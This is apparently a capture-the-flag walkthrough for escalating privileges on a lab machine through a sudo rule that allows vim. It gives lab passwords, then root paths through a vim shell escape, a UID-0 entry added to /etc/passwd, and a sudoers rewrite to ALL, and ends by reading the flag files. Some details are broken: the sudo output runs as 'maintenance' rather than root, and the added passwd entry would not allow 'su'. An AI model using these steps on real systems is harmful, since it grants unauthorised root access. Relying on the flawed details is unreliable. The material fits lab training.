# Method 4: Sudo Abuse via Maintenance User (Intermediate - 20-35 min)

## 🎯 Overview
Exploit weak sudo configuration for maintenance user.

## 🔑 Prerequisites
- SSH access to machine
- User enumeration skills
- Sudo knowledge

## 🛠️ Steps

### Step 1: SSH Access
```bash
ssh nexus@<IP>
# Password: nexuspass123
```

### Step 2: User Enumeration
```bash
# Find maintenance user among decoys
cat /etc/passwd | grep -E "(maintenance|backup|service|temp|test)"

# Expected output:
# maintenance:x:1001:1001::/home/maintenance:/bin/bash
# backup:x:1002:1002::/home/backup:/usr/sbin/nologin
# service:x:1003:1003::/home/service:/usr/sbin/nologin
# temp:x:1004:1004::/home/temp:/usr/sbin/nologin
# test:x:1005:1005::/home/test:/usr/sbin/nologin
```

### Step 3: Maintenance User Access
```bash
su - maintenance
# Password: maint123
```

### Step 4: Sudo Privilege Discovery
```bash
sudo -l
# Expected output:
# (maintenance) NOPASSWD: /usr/bin/vim
```

### Step 5: Privilege Escalation

#### Method A: Vim Shell Escape
```bash
sudo vim
# In vim: :!bash
# Now you're root
```

#### Method B: Edit Passwd File
```bash
sudo vim /etc/passwd
# Add: root2:x:0:0:root:/root:/bin/bash
# Save and: su root2
```

#### Method C: Edit Sudoers File
```bash
sudo vim /etc/sudoers.d/maintenance-vim
# Change to: maintenance ALL=(ALL) NOPASSWD: ALL
# Save and: sudo su
```

### Step 6: Capture Flags
```bash
# User flag
cat /home/nexus/user.txt

# Root flag
cat /root/root.txt
```

## 📊 Success Rate
- **Difficulty**: Intermediate
- **Success Rate**: 85%
- **Time Required**: 20-35 minutes

## 💡 Tips
- Maintenance user is hidden among 4 decoy accounts
- Check `/home/maintenance/.config/editor.conf` for hints
- Sudo rights are limited to vim only
- Vim shell escape is most reliable method

## ⚠️ Notes
- Decoy users have nologin shells
- Maintenance user has full bash shell
- Sudo configuration is in `/etc/sudoers.d/maintenance-vim`
- System logs contain sudo usage examples
